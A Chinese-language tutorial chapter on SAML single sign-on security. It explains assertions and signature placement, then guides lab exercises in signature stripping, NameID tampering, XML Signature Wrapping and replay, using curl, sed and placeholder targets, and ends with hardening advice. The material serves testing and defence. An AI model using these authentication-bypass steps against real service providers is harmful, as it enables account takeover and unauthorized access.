SAML：断言、签名与单点登录
========================================

本节导学
----------------------------------------
学完这一节，你能解码一次 SAML 登录里的 ``SAMLRequest`` 与 ``SAMLResponse``，能指出断言里哪几个字段决定"能不能进"，能手工做一次签名剥离与一次属性篡改，并解释 XML 签名为什么总在校验顺序上出问题。
前置知识：XML 基础与 Base64（见基础章）、HTTP 重定向与表单 POST（见 ``network/http``）、SSO 的整体定位见 ``sso``。
工作中的位置：企业内网与 SaaS 接入的门户。SAML 的问题从来不在密码学，而在"谁签的、签的是哪一段、SP 读的是不是签过的那一段"。

原理：一张盖章的介绍信
----------------------------------------
SAML 2.0 用 XML 传递"身份断言"。三个角色：用户（浏览器）、服务提供者 SP（你要访问的应用）、身份提供者 IdP（发断言的一方）。
类比：SP 是门卫，IdP 是人事部。用户先去人事部核身份，人事部开一张写清姓名、部门、有效期、给哪个门卫看的介绍信并盖章，用户拿信到门卫处。门卫只认章，不认人——所以章盖在哪一行、门卫读的是不是盖章那一行，就成了全部安全性的所在。

一次 SP 发起的登录是四步：

1. 用户访问 SP 的受保护资源，SP 生成 ``AuthnRequest``，通过重定向把浏览器送去 IdP
2. 用户在 IdP 完成认证（口令、MFA）
3. IdP 生成 ``Response``，其中含一个或多个 ``Assertion``，用私钥签名后通过自动提交表单 POST 回 SP 的 ACS 地址，形如 ``https://app.example.com/saml/acs``
4. SP 校验签名、受众、有效期、``InResponseTo``，通过则建立本地会话

因果链：断言是自包含的授权凭证 → 它由 IdP 签名而不是由通道保护 → 校验方必须自己判断"哪一段被签过"→ 只要签名覆盖范围与实际读取范围不一致，攻击者就能改内容而不破坏签名。

分类与判断
----------------------------------------
按消息绑定方式分三类，判据看参数位置：

- HTTP-Redirect：``SAMLRequest`` 或 ``SAMLResponse`` 放在查询串，deflate 压缩后 Base64。判据是能在 URL 里直接看到长串。
- HTTP-POST：Base64 的表单字段 ``SAMLResponse``，不压缩。判据是页面里有一个自动提交的 form。
- HTTP-Artifact：只传一个引用，SP 再用反向通道取断言。判据是参数很短且需要额外请求。

按签名位置分三类，判据看 ``ds:Signature`` 挂在哪个元素下：

- 只签 ``Response``：断言内容本身未签，取决于 SP 是否复用父级签名。
- 只签 ``Assertion``：最常见的正确做法，校验时必须以断言为签名基准。
- 两处都签或不签：前者易触发重复校验缺陷，后者在测试环境里常见，等于没有认证。

按校验要素分四类：签名与算法、``Audience`` 受众、``NotBefore``/``NotOnOrAfter`` 有效期、``InResponseTo`` 与 ``SubjectConfirmationData`` 的请求绑定。任何一项缺失都可能被重放或被跨 SP 使用。

前置知识速查
----------------------------------------
- 解码 Redirect 绑定：先 Base64 解码，再 zlib 解压（deflate，raw 模式）。
- 解码 POST 绑定：只需 Base64 解码，得到明文 XML。
- 关键字段：``Issuer``、``NameID``、``AttributeStatement``、``Conditions``、``SubjectConfirmationData``、``ds:Signature``。
- 规范化：XML 签名基于 C14N 后的字节，改空白与命名空间前缀都会影响验签，因此篡改要保留原结构。
- 校验顺序：先验签再读字段才是安全的；先解析再验签等于把未验证数据当可信输入。

观察与实验
----------------------------------------
准备：本地起一个 IdP（Keycloak 或 SimpleSAMLphp）与一个支持 SAML 的示例应用，浏览器开代理，把 ``PORT``、``TARGET``、``IDP_URL`` 换成实际值。

第一步：解码 AuthnRequest
----------------------------------------
::

    # Redirect 绑定：Base64 解码后解压，得到明文 XML
    python3 -c "
    import base64, zlib, sys, urllib.parse
    raw = sys.argv[1]
    data = base64.b64decode(urllib.parse.unquote(raw))
    print(zlib.decompress(data, -15).decode())" 'SAMLREQUEST_BASE64'

应看到：``<samlp:AuthnRequest>`` 里有 ``AssertionConsumerServiceURL``、``Destination``、``ID``。记下 ``ID``，它必须与后面 Response 的 ``InResponseTo`` 对应。

第二步：解码 Response 并标出四个关键点
----------------------------------------
::

    # POST 绑定不解压，直接 Base64 解
    echo 'SAMLRESPONSE_BASE64' | base64 -d | xmllint --format -

应看到：``<ds:Signature>`` 的位置（在 Response 下还是 Assertion 下）、``<saml:Conditions NotOnOrAfter="...">``、``<saml:Audience>TARGET</saml:Audience>``、``<saml:SubjectConfirmationData InResponseTo="...">``。把这四处抄成一张表，后续每条实验都对照这张表判断。

第三步：签名剥离
----------------------------------------
把 ``<ds:Signature>`` 整段删掉再提交。若 SP 只在"存在签名时校验"，删除后可能直接放行。

::

    # 提交到 ACS，观察是否建立了会话
    curl -s -i -X POST 'https://TARGET/saml/acs' \
      --data-urlencode "SAMLResponse=$(base64 -w0 forged.xml)" \
      -c cookies.txt

应看到：正常实现返回 4xx 与"缺少签名"之类提示；若返回 302 到首页并种下会话 cookie，说明签名是可选的，这条就是可写进报告的认证绕过。

第四步：属性与 NameID 篡改
----------------------------------------
在保留原结构的前提下改 ``NameID`` 或角色属性，再提交：

::

    # 只改文本内容，不动命名空间与空白，避免破坏规范化
    sed 's/<saml:NameID[^>]*>USER<\/saml:NameID>/<saml:NameID>ADMIN<\/saml:NameID>/' forged.xml

应看到：两侧都签的情况下必然失败；只签 Response 而 SP 读 Assertion 的实现可能通过——这正是"签了但没签对地方"的典型。

第五步：XML 签名包装（XSW）
----------------------------------------
思路是把原始已签名断言原封不动保留在文档某处（供验签通过），再插入一份内容被改过的伪造断言（供业务逻辑读取）。

::

    # 典型结构：让签名引用指向原件，把伪造件放在被读取的 XPath 位置
    <samlp:Response>
      <saml:Assertion ID="LEGIT"> ...原样保留的合法断言... </saml:Assertion>
      <saml:Assertion ID="FORGED"> ...NameID 改成 ADMIN... </saml:Assertion>
    </samlp:Response>

应看到：验签组件报告"签名有效"，而应用取到的 ``NameID`` 是 ``ADMIN``。判断依据是登录后的身份，而不是任何报错信息。用 SAML Raider 的 XSW 变体可以逐个试八种结构，观察哪种被接受。

第六步：有效期与重放
----------------------------------------
::

    # 把 NotOnOrAfter 改到很远的将来，或干脆删除 Conditions 节点
    grep -o 'NotOnOrAfter="[^"]*"' forged.xml
    # 再把同一份 Response 连提两次，看是否被接受
    for i in 1 2; do curl -s -o /dev/null -w '%{http_code}\n' -X POST 'https://TARGET/saml/acs' \
      --data-urlencode "SAMLResponse=$(base64 -w0 forged.xml)"; done

应看到：两次都成功即存在重放——SP 没有记录已用过的断言 ID。若 ``Conditions`` 可以整体删除而不报错，说明有效期校验是"有则查、无则放"。

常见攻击面与判读
----------------------------------------
- 签名剥离：``ds:Signature`` 缺失仍放行。判据是删签名后拿到会话。
- 签名位置错配：只签 Response，业务读 Assertion。判据是改断言文本后仍登录成功。
- XSW 包装：验签对象与读取对象不一致。判据是登录身份变成了你伪造的 ``NameID``。
- 注释截断与参数污染：``NameID`` 里插入 ``<!-- -->`` 或重复属性使两段解析器读出不同值。
- 重放：无 ``InResponseTo`` 绑定、无一次性记录。判据是同一断言重复提交均成功。
- 受众缺失：``Audience`` 未校验，A 应用的断言可拿去登 B 应用。
- XXE 与 DTD：解析器允许外部实体。判据是提交带 ``<!ENTITY>`` 的 XML 后出现回显或外带请求。

加固
----------------------------------------
- 强制要求断言级签名，且校验时以被读取的那一段为基准；签名算法白名单只留 RSA-SHA256 及以上。
- 用成熟库并关闭 DTD 与外部实体；解析前拒绝含 ``<!DOCTYPE`` 的文档。
- 校验 ``Audience``、``Destination``、``NotBefore``/``NotOnOrAfter``、``InResponseTo`` 四项，缺一即拒。
- 断言 ID 一次性使用并缓存到过期，防止重放；时钟偏差不超过分钟级。
- ACS 只接受 POST 且做 CSRF 防护；断开 IdP 元数据自动更新，改为定期人工复核证书。

常见坑
----------------------------------------
- 现象：解码出来是乱码。原因：Redirect 绑定是 raw deflate，用 ``-15`` 而不是默认窗口。
- 现象：改一个字符就验签失败。原因：C14N 对空白与命名空间敏感，只改文本节点，别动结构。
- 现象：删除签名后 SP 直接 500。原因：解析器把缺失签名当成异常，换"换签名公钥"或 XSW 路线。
- 现象：XSW 全部失败。原因：实现用了严格的 ID 唯一性检查，转去测受众与重放。
- 现象：本地成功、线上失败。原因：线上 SP 校验了 ``Destination`` 与证书指纹。

练习
----------------------------------------
1. 抓一次登录，把四个关键校验点抄成表，并标出各自缺失时的后果。
2. 做一次签名剥离，分别对只读 Response 与只读 Assertion 的两种实现记录结果。
3. 用 SAML Raider 试三种 XSW 变体，写出被接受的那种的结构差异。
4. 验证重放：同一断言提交两次，说明 SP 需要记录什么才能拦住。
5. 组合题：目标签了断言但没校验受众，设计一条从低权限应用跳到管理后台的路径，并给出修复顺序。

小结
----------------------------------------
原理：断言自包含且由 IdP 签名，SP 的全部安全性取决于"读的就是签过的"。
判据：签名位置、受众、有效期、请求绑定四项是否齐全。
动作：先解码定位关键字段，再逐项剥离与篡改，最后按加固清单复验。

参考链接
----------------------------------------
- `OASIS SAML 2.0 核心规范 <https://docs.oasis-open.org/security/saml/v2.0/saml-core-2.0-os.pdf>`_
- `OWASP SAML 安全速查表 <https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html>`_
- `PortSwigger: SAML 认证缺陷 <https://portswigger.net/web-security/authentication>`_
- `NIST SP 800-63C 联邦与断言 <https://pages.nist.gov/800-63-3/sp800-63c.html>`_